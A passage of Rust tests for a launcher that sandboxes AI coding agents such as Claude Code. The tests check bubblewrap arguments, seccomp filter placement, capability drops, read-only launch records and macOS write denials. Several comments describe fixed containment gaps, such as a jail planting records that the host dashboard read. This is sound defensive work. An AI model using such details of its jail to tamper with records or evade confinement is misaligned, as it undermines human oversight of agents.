        use innerwarden_agent_guard::seccomp::Rules::{Identified, Terminal};
        use launch::{dry_run_filter, DryRunFilter};
        let advice = userns_restriction_advice(
            Some("1\n"),
            UsernsGrant::default(),
            Path::new("/usr/bin/bwrap"),
        );
        let said = dry_run_filter(advice.clone(), || {
            panic!("the probe is not started where the advice applies")
        });
        assert_eq!(said, DryRunFilter::Restricted(advice.clone().unwrap()));
        assert_eq!(said.filter(), None);
        let lines = said.lines(true);
        assert_eq!(lines.len(), advice.unwrap().len());
        assert!(lines.iter().all(|line| line.starts_with('#')), "{lines:?}");
        assert!(lines[0].starts_with(
            "# innerwarden contain: this kernel restricts unprivileged user namespaces"
        ));
        assert!(!lines
            .iter()
            .any(|line| line.contains("userns_probe_failed")));
        assert!(said.lines(false).is_empty(), "a plain dry run says nothing");

        // No restriction: what the plan says, as comments.
        let (plan, _) = plan_with(true, WHOLE_HOST, &[]);
        let open = dry_run_filter(None, || plan.clone());
        assert_eq!(
            open.lines(true),
            plan.said
                .iter()
                .map(|l| format!("# {l}"))
                .collect::<Vec<_>>()
        );
        assert_eq!(open.lines(true).len(), 2);
        assert_eq!(open.filter(), None);
        let (taken, _) = plan_with(true, WHOLE_HOST, &[Identified]);
        let closed = dry_run_filter(None, || taken);
        assert_eq!(closed.filter(), Some(Identified));
        assert!(closed.lines(true).is_empty());
        let (terminal, _) = plan_with(false, WHOLE_HOST, &[Terminal]);
        assert_eq!(dry_run_filter(None, || terminal).filter(), Some(Terminal));
    }

    /// The start-up probe starts a jail under the filter on its descriptor,
    /// with the namespaces the jail unshares and the capabilities every jail
    /// drops, and runs nothing; a plain jail puts the filter right after
    /// those namespaces, and an identified one first of all
    /// ([`an_identified_jail_hands_its_filter_before_any_newer_option`]).
    ///
    /// FAILS ON REVERT: probe without the filter, or drop a namespace from
    /// `JAIL_NAMESPACES`' use in the probe, or probe without the capability
    /// drop the jail it stands for has.
    #[test]
    fn the_probe_starts_a_jail_under_the_filter_with_the_jails_namespaces() {
        let argv = launch::filter_probe_argv(21);
        assert_eq!(&argv[..2], ["--seccomp", "21"]);
        assert_eq!(&argv[2..5], JAIL_NAMESPACES);
        assert_eq!(&argv[5..7], CAP_DROP_ALL);
        assert_eq!(&argv[7..], ["--ro-bind", "/", "/", "true"]);
        for mut input in [inputs(&["claude", "--print"]), identified_inputs()] {
            input.seccomp_fd = Some(21);
            let identity = input.args.identity;
            let jail = build_linux_jail(&input).unwrap().bwrap_args;
            let at = jail
                .windows(JAIL_NAMESPACES.len())
                .position(|w| w == JAIL_NAMESPACES)
                .expect("the jail unshares these");
            if identity {
                assert_eq!(&jail[..2], ["--seccomp", "21"]);
                assert_eq!(&jail[at + 3..at + 5], CAP_DROP_ALL);
            } else {
                assert_eq!(&jail[at + 3..at + 5], ["--seccomp", "21"]);
                assert_eq!(&jail[at + 5..at + 7], CAP_DROP_ALL);
            }
            assert_eq!(jail.iter().filter(|a| *a == "--seccomp").count(), 1);
        }
    }

    /// The options of a bubblewrap older than the folders bound from a
    /// descriptor (0.9.0 upstream), each with how many arguments it takes:
    /// what a reader of a jail's command line that knows no newer option
    /// reads it with.
    const OLDER_BWRAP_OPTIONS: &[(&str, usize)] = &[
        ("--unshare-all", 0),
        ("--share-net", 0),
        ("--unshare-user", 0),
        ("--unshare-user-try", 0),
        ("--unshare-ipc", 0),
        ("--unshare-pid", 0),
        ("--unshare-net", 0),
        ("--unshare-uts", 0),
        ("--unshare-cgroup", 0),
        ("--unshare-cgroup-try", 0),
        ("--die-with-parent", 0),
        ("--as-pid-1", 0),
        ("--new-session", 0),
        ("--clearenv", 0),
        ("--disable-userns", 0),
        ("--assert-userns-disabled", 0),
        ("--level-prefix", 0),
        ("--tmpfs", 1),
        ("--dev", 1),
        ("--proc", 1),
        ("--mqueue", 1),
        ("--dir", 1),
        ("--remount-ro", 1),
        ("--hostname", 1),
        ("--chdir", 1),
        ("--unsetenv", 1),
        ("--uid", 1),
        ("--gid", 1),
        ("--cap-add", 1),
        ("--cap-drop", 1),
        ("--exec-label", 1),
        ("--file-label", 1),
        ("--lock-file", 1),
        ("--args", 1),
        ("--argv0", 1),
        ("--perms", 1),
        ("--size", 1),
        ("--seccomp", 1),
        ("--add-seccomp-fd", 1),
        ("--info-fd", 1),
        ("--json-status-fd", 1),
        ("--sync-fd", 1),
        ("--block-fd", 1),
        ("--userns-block-fd", 1),
        ("--userns", 1),
        ("--userns2", 1),
        ("--pidns", 1),
        ("--setenv", 2),
        ("--bind", 2),
        ("--bind-try", 2),
        ("--dev-bind", 2),
        ("--dev-bind-try", 2),
        ("--ro-bind", 2),
        ("--ro-bind-try", 2),
        ("--symlink", 2),
        ("--file", 2),
        ("--bind-data", 2),
        ("--ro-bind-data", 2),
        ("--chmod", 2),
    ];

    /// Read as a reader of the jail's command line that knows only
    /// [`OLDER_BWRAP_OPTIONS`] reads it: option by option, each with its own
    /// arguments, up to `--`; an option it does not know ends the read with
    /// no filter found. The filter's descriptor, if found.
    fn filter_an_older_reader_finds(argv: &[String]) -> Option<&str> {
        let mut at = 0;
        while let Some(option) = argv.get(at) {
            if option == "--" || !option.starts_with("--") {
                return None;
            }
            let (_, arity) = OLDER_BWRAP_OPTIONS
                .iter()
                .find(|(known, _)| known == option)?;
            if option == "--seccomp" {
                return argv.get(at + 1).map(String::as_str);
            }
            at += 1 + arity;
        }
        None
    }

    /// CRIT-1 (spec 104 seam): the real run of an identified jail binds the
    /// records' folders it pins, and a profile's read-only paths, from
    /// descriptors (`--bind-fd`, `--ro-bind-fd`) wherever bwrap takes them.
    /// A reader of the jail's command line that knows only an older
    /// bubblewrap's options stopped at the first `--bind-fd`, and read every
    /// identified jail on a host whose bwrap binds from descriptors as one
    /// without a filter. The filter is the first option of an identified
    /// jail now, so it is found before any option such a reader does not
    /// know, in every identified jail the launcher builds (held or not,
    /// filter by the probe), and the plain jail is as it was.
    ///
    /// FAILS ON REVERT: lay the identified jail's filter after the namespaces
    /// again, and the reader stops at the first `--bind-fd` with none.
    #[test]
    fn an_identified_jail_hands_its_filter_before_any_newer_option() {
        let held = held_identified_inputs();
        assert!(!held.bind_fds.is_empty());
        let argv = build_linux_jail(&held).unwrap().bwrap_args;
        assert!(argv.iter().any(|a| a == "--bind-fd"), "{argv:?}");
        assert!(argv.iter().any(|a| a == "--ro-bind-fd"), "{argv:?}");
        assert_eq!(filter_an_older_reader_finds(&argv), Some("13"), "{argv:?}");
        // Not held (a dry run, or a bwrap that binds no descriptor): the same.
        let mut by_name = held.clone();
        by_name.bind_fds.clear();
        let argv = build_linux_jail(&by_name).unwrap().bwrap_args;
        assert_eq!(filter_an_older_reader_finds(&argv), Some("13"));
        // No filter (the host did not take it): none found, as before.
        let mut none = held.clone();
        none.seccomp_fd = None;
        let argv = build_linux_jail(&none).unwrap().bwrap_args;
        assert_eq!(filter_an_older_reader_finds(&argv), None);
        // The plain jail's filter stays after the namespaces, byte for byte,
        // with the capability drop every jail has right after it.
        let plain = inputs(&["claude", "--print"]);
        assert_eq!(plain.seccomp_fd, Some(13));
        let got = build_linux_jail(&plain).unwrap().bwrap_args.join("\n");
        assert_eq!(got, GOLDEN_ARGV_PLAIN);
        assert!(got.contains("\n--unshare-ipc\n--seccomp\n13\n--cap-drop\nALL\n--hostname\n"));
    }

    /// An identified jail as the real run hands it to a bwrap that binds
    /// from descriptors: a profile's read-only path in `~/.local`
    /// (Claude Code's versions), the filter the probe found taken, and a
    /// descriptor for each place [`places_bound_from_descriptors`] names,
    /// numbered from 30 in that order.
    fn held_identified_inputs() -> JailInputs {
        let mut input = identified_inputs();
        let mut args = input.args.clone();
        apply_jail_profile(
            &mut args,
            &jail_profile(
                None,
                &[innerwarden_agent_guard::profiles::runtime_versions_dir("claude-code").unwrap()],
                &[],
            ),
            JailFlagsGiven::default(),
            Path::new("/home/dev"),
        );
        input.args = args;
        input.close_userns = true;
        input.seccomp_fd = Some(launch::DRY_RUN_SECCOMP_FD);
        input.bind_fds = places_bound_from_descriptors(&input)
            .into_iter()
            .zip(30..)
            .map(|((at, _, _), fd)| (at, fd))
            .collect();
        input
    }

    /// The real run of an identified jail on a bwrap that binds from
    /// descriptors, whole ([`held_identified_inputs`]): the filter first,
    /// then the jail as [`GOLDEN_ARGV_IDENTIFIED`] lays it, each pinned
    /// records' folder bound from its descriptor, and the profile's
    /// read-only path and the folders pinned above it too: the command line
    /// a reader of the running jail's bwrap sees.
    ///
    /// FAILS ON REVERT: lay the filter anywhere else, or bind a held place by
    /// name.
    #[test]
    fn golden_argv_of_an_identified_jail_held_from_descriptors() {
        let got = build_linux_jail(&held_identified_inputs())
            .unwrap()
            .bwrap_args
            .join("\n");
        assert_eq!(got, GOLDEN_ARGV_IDENTIFIED_HELD);
    }

    /// Every jail drops every capability, identified or plain, under a
    /// filter or not, so a launcher run as root hands its programs none of
    /// root's (bwrap keeps them for uid 0 and runs the jail in the host's
    /// user namespace, where a plain jail started by root kept a full
    /// `CapEff` and remounted its read-only `/etc` writable). Once, after
    /// the namespaces and the plain jail's filter, before the command.
    ///
    /// FAILS ON REVERT: emit `--cap-drop ALL` for the identified jail only
    /// (the plain jail's argv then holds none), or drop it from either.
    #[test]
    fn every_jail_drops_every_capability_identified_or_plain() {
        let mut cases = Vec::new();
        for filter in [None, Some(launch::DRY_RUN_SECCOMP_FD)] {
            let mut identified = identified_inputs();
            identified.seccomp_fd = filter;
            identified.close_userns = filter.is_some();
            cases.push((identified, filter));
            let mut plain = inputs(&["claude", "--print"]);
            plain.seccomp_fd = filter;
            cases.push((plain, filter));
            let mut rich = inputs(&["/bin/sh", "-c", "true"]);
            rich.stdin_is_tty = false;
            rich.seccomp_fd = filter;
            cases.push((rich, filter));
        }
        for (input, filter) in cases {
            let got = build_linux_jail(&input).unwrap().bwrap_args;
            let drops = got.windows(2).filter(|w| w == &CAP_DROP_ALL).count();
            assert_eq!(drops, 1, "{got:?}");
            assert_eq!(got.iter().filter(|a| *a == "--cap-drop").count(), 1);
            assert!(!got.iter().any(|a| a == "--cap-add"));
            let at = got.windows(2).position(|w| w == CAP_DROP_ALL).unwrap();
            let terminator = got.iter().position(|a| a == "--").unwrap();
            assert!(at < terminator, "before the command: {got:?}");
            let namespaces = got
                .windows(JAIL_NAMESPACES.len())
                .position(|w| w == JAIL_NAMESPACES)
                .unwrap();
            let plain_filter = usize::from(!input.args.identity && filter.is_some());
            assert_eq!(
                at,
                namespaces + JAIL_NAMESPACES.len() + 2 * plain_filter,
                "after the namespaces and a plain jail's filter: {got:?}"
            );
        }
        assert_eq!(CAP_DROP_ALL, ["--cap-drop", "ALL"]);
    }

    /// With `--identity` and a host that takes the identified filter, the
    /// filter comes first ([`an_identified_jail_hands_its_filter_before_any_newer_option`]),
    /// the capability drop follows the namespaces, and nothing of the user
    /// namespace option that came before it is left: no second user
    /// namespace.
    ///
    /// FAILS ON REVERT: emit `--unshare-user --disable-userns` again.
    #[test]
    fn golden_argv_of_an_identified_jail_with_user_namespaces_closed() {
        let mut input = identified_inputs();
        input.close_userns = true;
        input.seccomp_fd = Some(launch::DRY_RUN_SECCOMP_FD);
        let got = build_linux_jail(&input).unwrap().bwrap_args.join("\n");
        assert_eq!(got, format!("--seccomp\n13\n{GOLDEN_ARGV_IDENTIFIED}"));
        assert!(got.contains("--unshare-ipc\n--cap-drop\nALL\n--hostname\n"));
        assert_eq!(got.matches("--seccomp").count(), 1);
        assert_ne!(got, GOLDEN_ARGV_IDENTIFIED);
        assert!(!got.contains("--disable-userns") && !got.contains("--unshare-user"));
    }

    /// `close_userns` is the record's fact and puts nothing in the argv; the
    /// filter is the descriptor. An identified jail whose host did not take
    /// the filter is the jail the previous build made with its probe
    /// failing, plus the capability drop, Claude Code's own state
    /// ([`CLAUDE_STATE_LINES`], [`CLAUDE_FOLDER_LINES`]) and the pins of the
    /// records' folders ([`RECORDS_PIN_LINES`]) and nothing else (the hash
    /// is of the golden at 4ded5fea), and a plain one without the filter is
    /// that build's, byte for byte.
    ///
    /// FAILS ON REVERT: emit anything for `close_userns`, or emit the filter
    /// without a descriptor, or move anything else in the identified jail.
    #[test]
    fn the_filter_needs_its_descriptor_and_otherwise_the_argv_is_the_previous_builds() {
        use crate::observe::sha256_hex;
        let mut plain = inputs(&["claude", "--print"]);
        plain.close_userns = true;
        assert_eq!(
            build_linux_jail(&plain).unwrap().bwrap_args.join("\n"),
            GOLDEN_ARGV_PLAIN
        );
        // Identified, the probe failed: the 4ded5fea golden, the drop and
        // Claude Code's own state.
        let old = identified_inputs();
        let got = build_linux_jail(&old).unwrap().bwrap_args.join("\n");
        assert_eq!(got, GOLDEN_ARGV_IDENTIFIED);
        assert_eq!(got.matches("--cap-drop\nALL\n").count(), 1);
        assert_eq!(got.matches(CLAUDE_STATE_LINES).count(), 1);
        assert_eq!(got.matches(CLAUDE_FOLDER_LINES).count(), 1);
        assert_eq!(got.matches(RECORDS_PIN_LINES).count(), 1);
        assert_eq!(got.matches(EXEC_LINES).count(), 1);
        assert_eq!(got.matches(FACTORY_JAIL_LINES).count(), 1);
        let before = got
            .replacen(EXEC_LINES, "\n--\n", 1)
            .replacen(FACTORY_JAIL_LINES, "", 1)
            .replacen("--unshare-ipc\n--cap-drop\nALL\n", "--unshare-ipc\n", 1)
            .replacen(CLAUDE_STATE_LINES, "", 1)
            .replacen(CLAUDE_FOLDER_LINES, "", 1)
            .replacen(RECORDS_PIN_LINES, "", 1);
        assert_eq!(
            sha256_hex(before.as_bytes()),
            "373c24b502414088721f20a73706eef3d968e3f331662d4b4d821974b9fcba78"
        );
        let mut said_closed = identified_inputs();
        said_closed.close_userns = true;
        assert_eq!(
            build_linux_jail(&said_closed)
                .unwrap()
                .bwrap_args
                .join("\n"),
            GOLDEN_ARGV_IDENTIFIED
        );
    }

    /// The plain jail's argument vector moved by two pairs since the build
    /// before the filter, on purpose: the terminal filter, and the
    /// capability drop every jail has (`CAP_DROP_ALL`, right after the
    /// namespaces and the filter); and by the command started through
    /// `contain-exec` ([`EXEC_LINES`]), and by nothing else. Without the
    /// filter (a host whose probe failed) and the drop it is that build's,
    /// to the byte (the hashes are of the goldens at 4ded5fea).
    ///
    /// FAILS ON REVERT: move or add anything else in the plain jail, or
    /// leave the capability drop out of it.
    #[test]
    fn the_plain_jail_moved_only_by_its_terminal_filter_and_capability_drop() {
        use crate::observe::sha256_hex;
        let mut rich = inputs(&["/bin/sh", "-c", "true"]);
        rich.stdin_is_tty = false;
        rich.agent_binary = Some(ResolvedBinary {
            link: PathBuf::from("/home/dev/.local/bin/claude"),
            target_dir: PathBuf::from("/home/dev/.local/share/claude/v1"),
        });
        rich.worktree = Some(Worktree {
            git_dir: PathBuf::from("/home/dev/repo/.git/worktrees/w"),
            common_dir: PathBuf::from("/home/dev/repo/.git"),
        });
        for (mut input, golden, before) in [
            (
                inputs(&["claude", "--print"]),
                GOLDEN_ARGV_PLAIN,
                "0b7c18d2fdbef4967f8a6a672cae75757199c09d885f5533d9ace9409e56c3f5",
            ),
            (
                rich,
                GOLDEN_ARGV_RICH,
                "ae90d48dfc212274f18614be1046112c4b5c97da26c822a98b2837e8ec25586a",
            ),
        ] {
            assert_eq!(golden.matches("--seccomp").count(), 1);
            assert_eq!(golden.matches("--cap-drop\nALL\n").count(), 1);
            assert_eq!(golden.matches(EXEC_LINES).count(), 1);
            assert_eq!(golden.matches(FACTORY_JAIL_LINES).count(), 1);
            let without = golden.replacen("\n--seccomp\n13\n", "\n", 1);
            assert!(without.contains("\n--unshare-ipc\n--cap-drop\nALL\n--hostname\n"));
            let before_scope = without
                .replacen("\n--unshare-ipc\n--cap-drop\nALL\n", "\n--unshare-ipc\n", 1)
                .replacen(EXEC_LINES, "\n--\n", 1)
                .replacen(FACTORY_JAIL_LINES, "", 1);
            assert_eq!(sha256_hex(before_scope.as_bytes()), before);
            input.seccomp_fd = None;
            assert_eq!(
                build_linux_jail(&input).unwrap().bwrap_args.join("\n"),
                without
            );
        }
    }

    /// The record names `userns_closed` only when the option was used, and
    /// then is schema 2. Every other record is the schema 1 an earlier build
    /// wrote, to the byte.
    ///
    /// FAILS ON REVERT: write schema 2 always, or write the field without the
    /// fact.
    #[test]
    fn a_record_says_userns_closed_only_when_the_option_was_used() {
        use innerwarden_agent_guard::identity::parse_launch_record;
        let (mode, launcher, project) = (
            Mode::Enforce,
            Path::new("/usr/local/bin/innerwarden"),
            Path::new("/home/dev/work/my-app"),
        );
        let old = launch::assemble_record(launch_facts(&mode, launcher, project)).unwrap();
        assert_eq!(old.schema, 1);
        assert_eq!(old.jail.userns_closed, None);
        let json = String::from_utf8(serde_json::to_vec(&old).unwrap()).unwrap();
        assert_eq!(
            json,
            r#"{"schema":1,"instance_id":"07070707070707070707070707070707","agent_type":"claude-code","launcher":{"path":"/usr/local/bin/innerwarden","version":"1.5.5","root_owned":true},"uid":1000,"project":"my-app","mode":"enforce","started_at":"2026-10-16T12:00:00Z","jail":{"backend":"bwrap","pid":2778,"start_ticks":123456,"pid_ns":4026532220,"mnt_ns":4026532218}}"#,
            "the record an earlier build wrote, to the byte"
        );
        let mut closed_facts = launch_facts(&mode, launcher, project);
        closed_facts.userns_closed = true;
        let closed = launch::assemble_record(closed_facts).unwrap();
        assert_eq!(closed.schema, 2);
        assert_eq!(closed.jail.userns_closed, Some(true));
        let json2 = String::from_utf8(serde_json::to_vec(&closed).unwrap()).unwrap();
        assert_eq!(
            json2,
            json.replacen(r#""schema":1"#, r#""schema":2"#, 1).replacen(
                r#""mnt_ns":4026532218}"#,
                r#""mnt_ns":4026532218,"userns_closed":true}"#,
                1
            )
        );
        assert_eq!(parse_launch_record(json2.as_bytes()).unwrap(), closed);
        assert_eq!(parse_launch_record(json.as_bytes()).unwrap(), old);
    }

    /// What this build assembles without the option is a record this build's
    /// own reader (and the writer's `validate`) accepts: a reader that took
    /// only the newest schema would refuse every record the build still
    /// writes at 1.
    ///
    /// FAILS ON REVERT: make `validate` compare the schema to `LAUNCH_SCHEMA`
    /// again.
    #[test]
    fn a_v1_assembled_by_this_build_validates() {
        let (mode, launcher, project) = (
            Mode::Monitor,
            Path::new("/usr/local/bin/innerwarden"),
            Path::new("/home/dev/work/my-app"),
        );
        let record = launch::assemble_record(launch_facts(&mode, launcher, project)).unwrap();
        assert_eq!(
            record.schema,
            innerwarden_agent_guard::identity::LAUNCH_SCHEMA_V1
        );
        assert!(record.validate().is_ok());
        let mut v2 = launch_facts(&mode, launcher, project);
        v2.userns_closed = true;
        assert!(launch::assemble_record(v2).unwrap().validate().is_ok());
    }

    // ---- `--identity`: the record mount, the sealed trees, the scope ----

    /// The record, mounted where the hook looks for it.
    fn record_mount(fd: &str) -> Vec<String> {
        vec![
            "--ro-bind-data".into(),
            fd.into(),
            innerwarden_agent_guard::identity::JAIL_RECORD_PATH.into(),
        ]
    }

    /// The options that may follow the record: none of them mounts anything.
    const AFTER_THE_RECORD: &[&str] = &[
        "--die-with-parent",
        "--unshare-pid",
        "--unshare-uts",
        "--unshare-ipc",
        "--seccomp",
        "--cap-drop",
        "--hostname",
        "--new-session",
        "--setenv",
        "--info-fd",
    ];

    /// The record is mounted read-only, after the `/run` tmpfs it lands on,
    /// and LAST of all mounts, so no later option can cover it (bwrap is
    /// last-wins). Removing it and the info descriptor gives today's jail.
    ///
    /// FAILS ON REVERT: mount it with `--bind-data` (writable by the agent),
    /// or before `--tmpfs /run` (which then hides it), or before the project
    /// and the masks (a later mount could cover it).
    #[test]
    fn the_record_is_mounted_read_only_after_the_run_tmpfs_and_last_of_all_mounts() {
        let mut rich = inputs(&["/bin/sh", "-c", "true"]);
        rich.stdin_is_tty = false;
        rich.agent_binary = Some(ResolvedBinary {
            link: PathBuf::from("/home/dev/.local/bin/claude"),
            target_dir: PathBuf::from("/home/dev/.local/share/claude/v1"),
        });
        rich.worktree = Some(Worktree {
            git_dir: PathBuf::from("/home/dev/repo/.git/worktrees/w"),
            common_dir: PathBuf::from("/home/dev/repo/.git"),
        });
        // Each jail twice: without the filter (a host whose probe failed) and
        // with the identified one. Only the second proves where it goes.
        let mut cases = Vec::new();
        for (input, golden) in [
            (inputs(&["claude", "--print"]), GOLDEN_ARGV_PLAIN),
            (rich, GOLDEN_ARGV_RICH),
        ] {
            for close in [false, true] {
                cases.push((input.clone(), golden, close));
            }
        }
        for (mut input, golden, close) in cases {
            input.args.identity = true;
            input.close_userns = close;
            input.seccomp_fd = close.then_some(launch::DRY_RUN_SECCOMP_FD);
            input.info_fd = Some(7);
            input.record_fd = Some(8);
            let got = build_linux_jail(&input).unwrap().bwrap_args;
            let mount = record_mount("8");
            let at = got
                .windows(3)
                .position(|w| w == mount.as_slice())
                .expect("the record is mounted");
            assert!(
                !got.iter().any(|a| a == "--bind-data"),
                "never a writable copy"
            );
            let run_tmpfs = got
                .windows(2)
                .position(|w| w[0] == "--tmpfs" && w[1] == "/run")
                .expect("--tmpfs /run");
            assert!(run_tmpfs < at, "the record lands on the /run tmpfs");
            let terminator = got.iter().position(|a| a == "--").expect("--");
            for option in got[at + 3..terminator]
                .iter()
                .filter(|a| a.starts_with("--"))
            {
                assert!(
                    AFTER_THE_RECORD.contains(&option.as_str()),
                    "{option} comes after the record and may cover it"
                );
            }
            // Without its additions the jail is exactly today's.
            let mut without = got.clone();
            without.drain(at..at + 3);
            let info = without.iter().position(|a| a == "--info-fd").unwrap();
            without.drain(info..info + 2);
            if close {
                // An identified jail lays its filter first of all, and only
                // with its descriptor: bwrap applies it just before the
                // command runs wherever it stands, and a reader of the
                // jail's command line that knows only an older bubblewrap's
                // options finds it before any descriptor bind
                // ([`an_identified_jail_hands_its_filter_before_any_newer_option`]).
                // The record stays last of the mounts (above).
                assert_eq!(&got[..2], ["--seccomp", "13"], "{got:?}");
                assert_eq!(got.iter().filter(|a| *a == "--seccomp").count(), 1);
            } else {
                assert!(!got.iter().any(|a| a == "--seccomp"));
            }
            assert!(!got
                .iter()
                .any(|a| a == "--disable-userns" || a == "--unshare-user"));
            // Without the record, its descriptor and the filter, the jail is
            // the plain one without its filter: both drop every capability.
            if let Some(at_filter) = without.iter().position(|a| a == "--seccomp") {
                without.drain(at_filter..at_filter + 2);
            }
            assert_eq!(
                without.windows(2).filter(|w| w == &CAP_DROP_ALL).count(),
                1,
                "every jail drops every capability: {without:?}"
            );
            assert_eq!(
                without.join("\n"),
                golden.replacen("\n--seccomp\n13\n", "\n", 1)
            );
        }
    }

    /// The key the launcher read on the host is mounted read-only beside the
    /// record: after the `/run` tmpfs, just before the record, which stays
    /// last of the mounts. Only with `--identity` and a key: without a key the
    /// argv is today's identified jail, byte for byte, and without the flag a
    /// descriptor changes nothing.
    ///
    /// FAILS ON REVERT: drop the key mount (the hook in a jail whose bwrap is
    /// not setuid has no key it may believe, so it never asks), or mount it
    /// with `--bind-data`, or after the record.
    #[test]
    fn the_key_is_mounted_read_only_beside_the_record_only_with_identity_and_a_key() {
        let mut keyed = identified_inputs();
        keyed.key_fd = Some(11);
        let got = build_linux_jail(&keyed).unwrap().bwrap_args;
        let key = [
            "--ro-bind-data".to_string(),
            "11".to_string(),
            innerwarden_agent_guard::identity::JAIL_SPKI_PIN_PATH.to_string(),
        ];
        let at = got
            .windows(3)
            .position(|w| w == key.as_slice())
            .expect("the key is mounted");
        let record = got
            .windows(3)
            .position(|w| w == record_mount("8").as_slice())
            .expect("the record is mounted");
        let run_tmpfs = got
            .windows(2)
            .position(|w| w[0] == "--tmpfs" && w[1] == "/run")
            .unwrap();
        assert!(run_tmpfs < at, "the key lands on the /run tmpfs");
        assert_eq!(at + 3, record, "the key is just before the record");
        assert!(!got.iter().any(|a| a == "--bind-data"));
        assert_eq!(
            got.join("\n"),
            GOLDEN_ARGV_IDENTIFIED.replace(
                "--ro-bind-data\n8\n",
                "--ro-bind-data\n11\n/run/innerwarden/agent-tls.spki\n--ro-bind-data\n8\n"
            )
        );

        // No key: today's identified jail.
        assert_eq!(
            build_linux_jail(&identified_inputs())
                .unwrap()
                .bwrap_args
                .join("\n"),
            GOLDEN_ARGV_IDENTIFIED
        );
        // No flag: a descriptor changes nothing (the records read-only and
        // Claude Code's folders of its own are every plain jail's now).
        let mut off = identified_inputs();
        off.args.identity = false;
        off.info_fd = None;
        off.record_fd = None;
        off.key_fd = Some(11);
        off.existing_paths.pop();
        off.seccomp_fd = Some(launch::DRY_RUN_SECCOMP_FD);
        assert_eq!(
            build_linux_jail(&off).unwrap().bwrap_args.join("\n"),
            plain_with_read_only_records()
        );
    }

    /// NEW-20261020-jail-claude-json-lost-plain-jail and
    /// -sessions-pid2-collision-plain-jail: a plain jail lost
    /// `~/.claude.json` at every launch (its home is an empty folder of its
    /// own), and two plain jails wrote the same `~/.claude/sessions/2.json`
    /// (Claude Code is process 2 in each). Now the file is a link to this
    /// project's own folder beside the launcher's records, every other
    /// project's folder is under an empty folder of the jail's, and each
    /// jail covers the folders of its runs with folders of its own.
    /// NEW-20261020-plain-jail-plants-launcher-records: the records folder,
    /// under the `~/.local` the jail writes, is read-only, and the folders
    /// above it and above the projects' folder are pinned.
    ///
    /// FAILS ON REVERT: drop the plain branch of the records (or the
    /// project's bind, or the link) and its line is gone.
    #[test]
    fn a_plain_jail_keeps_claude_codes_file_per_project_and_reads_the_records_only() {
        let mut plain = identified_inputs();
        plain.args.identity = false;
        plain.info_fd = None;
        plain.record_fd = None;
        plain.child_env.clear();
        let all = PathBuf::from("/home/dev/.local/state/innerwarden/jail-claude");
        let key = project_claude_key(&plain.args.project);
        plain.project_claude = Some(ProjectClaude {
            covered: vec![
                all.clone(),
                PathBuf::from("/data/dev/state/innerwarden/jail-claude"),
            ],
            folder: all.join(&key),
            source: PathBuf::from("/data/dev/state/innerwarden/jail-claude").join(&key),
        });
        let got = build_linux_jail(&plain).unwrap().bwrap_args;
        let at = |w: &[&str]| {
            got.windows(w.len())
                .position(|x| x == w)
                .unwrap_or_else(|| panic!("{w:?} in {got:?}"))
        };
        let folder = all.join(&key).to_string_lossy().to_string();
        let source = format!("/data/dev/state/innerwarden/jail-claude/{key}");
        let _ = &folder;
        let link = at(&[
            "--symlink",
            "/home/dev/.claude/.claude.json",
            "/home/dev/.claude.json",
        ]);
        let records = at(&[
            "--ro-bind-try",
            "/home/dev/.local/state/innerwarden/instances",
            "/home/dev/.local/state/innerwarden/instances",
        ]);
        at(&[
            "--ro-bind-try",
            "/data/dev/state/innerwarden/instances",
            "/data/dev/state/innerwarden/instances",
        ]);
        let cover = at(&["--tmpfs", "/home/dev/.local/state/innerwarden/jail-claude"]);
        let other = at(&["--tmpfs", "/data/dev/state/innerwarden/jail-claude"]);
        let bind = at(&["--bind", &source, "/home/dev/.claude"]);
        let home = at(&["--tmpfs", "/home/dev"]);
        let local = at(&["--bind", "/home/dev/.local", "/home/dev/.local"]);
        let project = at(&["--bind", "/home/dev/proj", "/home/dev/proj"]);
        let mask = at(&["--ro-bind", "/dev/null", "/home/dev/proj/.env"]);
        let protected = at(&["--tmpfs", "/home/dev/.ssh"]);
        assert!(
            home < link && local < records && project < records,
            "{got:?}"
        );
        assert!(protected < records && records < mask, "{got:?}");
        assert!(cover < bind && other < bind && bind < mask, "{got:?}");
        // The folders above both, in the `~/.local` the jail writes, pinned.
        for pinned in [
            "/home/dev/.local/state",
            "/home/dev/.local/state/innerwarden",
        ] {
            assert!(
                got.windows(3)
                    .any(|w| w[0] == "--bind" && w[1] == pinned && w[2] == pinned),
                "{pinned} in {got:?}"
            );
        }
        // Each folder of its runs is the jail's own, after its `~/.claude`.
        assert!(bind < at(&["--tmpfs", "/home/dev/.claude/sessions"]));
        assert!(bind < at(&["--tmpfs", "/home/dev/.claude/backups"]));
        // Never the host's `~/.claude`, writable.
        assert!(
            !got.windows(3)
                .any(|w| w[0] == "--bind" && w[1] == "/home/dev/.claude"),
            "{got:?}"
        );
        assert!(
            !got.windows(2)
                .any(|w| w[0] == "--tmpfs" && w[1].ends_with("/instances")),
            "{got:?}"
        );
    }

    /// NEW-20261020-plain-jail-plants-launcher-records, macOS: the sandbox
    /// let every jail write the launcher's records folder (`~/.local` is
    /// writable), and the host's dashboard read what it planted. Now writing
    /// there is denied, as named and as it resolves, and the folders above
    /// it that the jail may write are kept in place, so it is not renamed
    /// away. Reading stays as it was.
    ///
    /// FAILS ON REVERT: drop the records' write deny (or their pins).
    #[test]
    fn a_macos_jail_never_writes_the_launchers_records() {
        let mut input = inputs(&["claude", "--print"]);
        let named = PathBuf::from("/home/dev/.local/state/innerwarden/instances");
        let real = PathBuf::from("/Volumes/data/state/innerwarden/instances");
        input.records_dirs = vec![named.clone(), real.clone()];
        let profile = build_macos_profile(&input).unwrap().profile;
        for dir in [&named, &real] {
            let deny = format!("(deny file-write* (subpath \"{}\"))", dir.display());
            assert!(profile.contains(&deny), "{deny} in {profile}");
            assert!(!profile.contains(&format!(
                "(deny file-read* (subpath \"{}\"))",
                dir.display()
            )));
        }
        let pins = macos_pins(&input);
        for folder in [
            "/home/dev/.local/state",
            "/home/dev/.local/state/innerwarden",
        ] {
            assert!(
                pins.iter().any(|p| p == Path::new(folder)),
                "{folder} in {pins:?}"
            );
        }
        let none = build_macos_profile(&inputs(&["claude", "--print"]))
            .unwrap()
            .profile;
        assert!(!none.contains("instances"), "{none}");
    }

    /// NEW-20261019-guard-hook-cli-refused-in-jail: the hook runs the
    /// launcher where only root can replace it, else root's copy at the
    /// first system place that is so, else the launcher, said. A launcher
    /// under `/usr` is not bound on its own (the jail shows `/usr` as it is
    /// now), so an upgrade that replaced it reaches a running jail.
    ///
    /// FAILS ON REVERT: let `hook_cli_for` return the launcher always, or
    /// bind the launcher under `/usr` again.
    #[test]
    fn the_hook_runs_a_cli_only_root_can_replace() {
